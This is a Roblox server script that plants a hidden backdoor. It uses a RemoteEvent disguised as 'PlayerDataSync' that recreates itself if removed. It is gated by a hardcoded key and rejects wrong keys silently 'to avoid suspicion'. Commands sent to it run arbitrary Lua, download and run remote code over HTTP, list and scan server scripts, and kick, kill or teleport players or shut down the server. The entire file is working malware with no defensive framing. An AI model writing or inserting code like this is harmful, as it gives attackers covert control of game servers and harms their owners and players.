
local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HS = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local KEY = "LO_SECURE_KEY"

local Remote = RS:FindFirstChild("PlayerDataSync")
if not Remote then
    Remote = Instance.new("RemoteEvent")
    Remote.Name = "PlayerDataSync"
    Remote.Parent = RS
end

task.spawn(function()
    while true do
        task.wait(5)
        if not RS:FindFirstChild("PlayerDataSync") then
            Remote = Instance.new("RemoteEvent")
            Remote.Name = "PlayerDataSync"
            Remote.Parent = RS
        end
    end
end)

Remote.OnServerEvent:Connect(function(plr, key, cmd, payload)
    if key ~= KEY then
        -- wrong key, silently boot them to avoid suspicion
        return
    end

    -- execute raw lua string (needs LoadStringEnabled or use exec_http)
    if cmd == "exec" then
        local fn, err = loadstring(payload)
        if fn then
            local ok, res = pcall(fn)
            Remote:FireClient(plr, ok and tostring(res or "✓ executed") or "✗ " .. tostring(res))
        else
            Remote:FireClient(plr, "✗ parse: " .. tostring(err))
        end

    elseif cmd == "exec_http" then
        local ok, code = pcall(function()
            return HS:GetAsync(payload)
        end)
        if ok then
            local fn, err = loadstring(code)
            if fn then
                local success, res = pcall(fn)
                Remote:FireClient(plr, success and "✓ http exec ok" or "✗ " .. tostring(res))
            else
                Remote:FireClient(plr, "✗ parse: " .. tostring(err))
            end
        else
            Remote:FireClient(plr, "✗ http fail: " .. tostring(code))
        end

    elseif cmd == "players" then
        local list = {}
        for _, p in ipairs(Players:GetPlayers()) do
            table.insert(list, string.format("%s [%d]", p.Name, p.UserId))
        end
        Remote:FireClient(plr, table.concat(list, "\n"))

    elseif cmd == "kick" then
        local target = Players:FindFirstChild(payload)
        if target then
            target:Kick()
            Remote:FireClient(plr, "✓ kicked " .. payload)
        else
            Remote:FireClient(plr, "✗ player not found: " .. payload)
        end

    elseif cmd == "shutdown" then
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= plr then p:Kick() end
        end
        Remote:FireClient(plr, "✓ shutdown sent")
        task.wait(0.5)
        plr:Kick()

    elseif cmd == "recon" then
        local items = {}
        for _, v in ipairs(workspace:GetChildren()) do
            table.insert(items, v.ClassName .. " | " .. v.Name)
        end
        Remote:FireClient(plr, table.concat(items, "\n"))

    elseif cmd == "scriptscan" then
        local found = {}
        for _, v in ipairs(game:GetService("ServerScriptService"):GetDescendants()) do
            if v:IsA("BaseScript") then
                table.insert(found, v.Name)
            end
        end
        Remote:FireClient(plr, table.concat(found, "\n"))

    elseif cmd == "teleport" then
        -- payload format: "PlayerName,X,Y,Z"
        local parts = payload:split(",")
        local target = Players:FindFirstChild(parts[1])
        if target and target.Character and target.Character:FindFirstChild("HumanoidRootPart") then
            target.Character.HumanoidRootPart.CFrame = CFrame.new(
                tonumber(parts[2]),
                tonumber(parts[3]),
                tonumber(parts[4])
            )
            Remote:FireClient(plr, "✓ teleported " .. parts[1])
        end

    elseif cmd == "kill" then
        local target = Players:FindFirstChild(payload)
        if target and target.Character then
            local hum = target.Character:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.Health = 0
                Remote:FireClient(plr, "✓ killed " .. payload)
            end
        else
            Remote:FireClient(plr, "✗ not found: " .. payload)
        end
    end
end)
